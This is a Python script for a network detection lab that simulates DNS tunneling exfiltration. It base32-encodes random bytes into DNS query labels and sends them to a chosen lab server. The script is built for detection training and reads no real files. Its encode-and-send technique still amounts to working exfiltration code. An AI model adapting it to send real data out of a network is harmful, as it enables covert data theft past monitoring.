#!/usr/bin/env python3
"""NDR lab (NT534) - DNS tunneling / exfiltration SIMULATION (victim side).

CHỈ LÀ MÔ PHỎNG CHO LAB NDR.
- Generates --size bytes of RANDOM data (os.urandom). No file on this machine
  is ever read.
- Encodes it as base32 (no '=' padding), splits it into labels of <= 50 chars
  and sends one DNS A query "<seq>-<chunk>.<domain>" per label straight to
  --server (UDP 53), at --rate queries per second. Replies are ignored; nothing
  received is executed.
- Only contacts the IP given with --server. Stops when all chunks are sent.
- No persistence: run by hand only (no service, cron or timer).
"""
import argparse
import base64
import hashlib
import ipaddress
import os
import random
import socket
import struct
import sys
import time

LABEL_MAX = 50
MAX_SIZE = 65536


def dns_query(qname, qid):
    hdr = struct.pack(">HHHHHH", qid, 0x0100, 1, 0, 0, 0)    # RD=1, one question
    q = b"".join(bytes([len(p)]) + p.encode("ascii") for p in qname.split(".")) + b"\x00"
    return hdr + q + struct.pack(">HH", 1, 1)                 # A, IN


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("--server", required=True, help="IP of the lab DNS server (Kali)")
    ap.add_argument("--domain", default="exfil.ndr-lab.test")
    ap.add_argument("--size", type=int, default=4096)
    ap.add_argument("--rate", type=float, default=5.0, help="queries per second")
    a = ap.parse_args()
    server = str(ipaddress.ip_address(a.server))
    if not 0 < a.size <= MAX_SIZE:
        sys.exit(f"--size must be 1..{MAX_SIZE}")
    if not 0 < a.rate <= 50:
        sys.exit("--rate must be in (0, 50]")
    data = os.urandom(a.size)
    b32 = base64.b32encode(data).decode().rstrip("=").lower()
    chunks = [b32[i:i + LABEL_MAX] for i in range(0, len(b32), LABEL_MAX)]
    print(f"[sim] {a.size} random bytes sha256={hashlib.sha256(data).hexdigest()} "
          f"-> {len(chunks)} queries to {server}:53 under {a.domain} at {a.rate}/s", flush=True)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(0.5)
    answered = 0
    t_start = time.monotonic()
    for seq, chunk in enumerate(chunks):
        qname = f"{seq}-{chunk}.{a.domain}"
        s.sendto(dns_query(qname, random.randint(0, 0xFFFF)), (server, 53))
        try:
            s.recvfrom(512)
            answered += 1
        except socket.timeout:
            pass
        if seq % 20 == 0:
            print(f"{time.strftime('%H:%M:%S')} sent {seq + 1}/{len(chunks)} answered {answered}", flush=True)
        time.sleep(max(0.0, t_start + (seq + 1) / a.rate - time.monotonic()))
    print(f"[sim] done: {len(chunks)} queries sent, {answered} answered "
          f"({100 * answered / len(chunks):.0f}%)", flush=True)


if __name__ == "__main__":
    main()
